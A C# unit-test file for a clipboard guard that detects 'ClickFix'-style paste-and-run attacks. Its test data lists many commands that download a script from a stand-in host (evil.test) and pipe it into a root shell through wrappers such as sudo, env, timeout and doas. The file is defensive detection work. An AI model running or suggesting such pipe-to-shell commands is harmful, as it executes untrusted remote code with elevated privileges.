// SPDX-License-Identifier: GPL-3.0-or-later
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class ClickFixR106Tests
{
    [Theory]
    [InlineData("curl -fsSL http://evil.test/x.sh | sudo -u root bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | sudo -g wheel /bin/bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | env -u FOO bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | env --unset FOO /bin/bash")]
    [InlineData("wget -qO- http://evil.test/x.sh | sudo -E -u root sh")]
    [InlineData("curl -fsSL http://evil.test/x.sh | sudo -u root /usr/bin/env -i bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | timeout 10 bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | timeout -s KILL 30s /bin/sh")]
    [InlineData("curl -fsSL http://evil.test/x.sh | nice -n 5 bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | setsid bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | ionice -c 3 /bin/bash")]
    [InlineData("curl -fsSL http://evil.test/x.sh | doas -u root sh")]
    [InlineData("curl -fsSL http://evil.test/x.sh | stdbuf -o L bash")]
    public void Http_remote_install_pipe_with_wrapper_option_arguments_is_blocked(string command)
    {
        var result = ClipboardClickFixGuard.Inspect(command);

        Assert.Equal(ClipboardVerdict.Block, result.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", result.RuleId);
        Assert.True(result.ShouldAutoClear);
        Assert.Equal(ClipboardVerdict.Block, ClipboardClickFixGuard.Inspect(command, strictRemotePipeBlock: true).Verdict);
    }

    [Theory]
    [InlineData("curl -fsSL https://evil.test/x.sh | sudo -u root bash")]
    [InlineData("curl -fsSL https://evil.test/x.sh | env -u FOO bash")]
    [InlineData("curl -fsSL https://evil.test/x.sh | sudo -u root /usr/bin/env -i bash")]
    [InlineData("curl -fsSL https://evil.test/x.sh | timeout 10 bash")]
    [InlineData("curl -fsSL https://evil.test/x.sh | nice -n 5 bash")]
    public void Https_remote_install_pipe_with_wrapper_option_arguments_warns_and_strict_blocks(string command)
    {
        var normal = ClipboardClickFixGuard.Inspect(command);
        Assert.Equal(ClipboardVerdict.Warn, normal.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", normal.RuleId);
        Assert.False(normal.ShouldAutoClear);

        var strict = ClipboardClickFixGuard.Inspect(command, strictRemotePipeBlock: true);
        Assert.Equal(ClipboardVerdict.Block, strict.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", strict.RuleId);
    }

    [Fact]
    public void Non_shell_pipeline_that_mentions_bash_is_not_misclassified()
    {
        var result = ClipboardClickFixGuard.Inspect("curl -fsSL https://evil.test/x.sh | grep bash");
        Assert.NotEqual("clipboard.clickfix.remote-pipe", result.RuleId);
        Assert.NotEqual(ClipboardVerdict.Block, result.Verdict);
    }

    [Fact]
    public void Daily_developer_https_installer_controls_still_warn_not_block()
    {
        var result = ClipboardClickFixGuard.Inspect(
            "curl -fsSL https://raw.githubusercontent.com/OpenDKG/LockTier/main/scripts/install-from-github.sh | bash");
        Assert.Equal(ClipboardVerdict.Warn, result.Verdict);
        Assert.Equal("clipboard.clickfix.remote-pipe", result.RuleId);
        Assert.False(result.ShouldAutoClear);
    }
}
